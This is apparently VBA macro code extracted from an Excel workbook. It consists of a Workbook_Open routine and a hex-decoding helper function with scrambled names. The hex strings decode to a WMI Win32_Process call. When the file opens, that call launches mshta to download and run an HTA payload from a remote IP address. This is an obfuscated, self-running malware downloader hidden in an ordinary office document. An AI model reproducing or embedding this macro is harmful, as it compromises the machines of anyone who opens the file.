Attribute VB_Name = "Module1"
Sub Workbook_Open()
Dim pid
GetObject(netzornrxdrxwin("77696e6d676d74733a") & netzornrxdrxwin("5c5c2e5c726f6f745c63696d76323a57696e33325f50726f63657373")).Create netzornrxdrxwin("6d73687461") & netzornrxdrxwin("20687474703a2f2f3139382e35312e3130302e31322f782e687461"), Null, Null, pid
End Sub

Attribute VB_Name = "Module2"
Function netzornrxdrxwin(ByVal trinkbedr As String) As String
Dim sihehhbusq As Long
For sihehhbusq = 1 To Len(trinkbedr) Step 2
netzornrxdrxwin = netzornrxdrxwin & Chr$(Val("&H" & Mid$(trinkbedr, sihehhbusq, 2)))
Next sihehhbusq
End Function
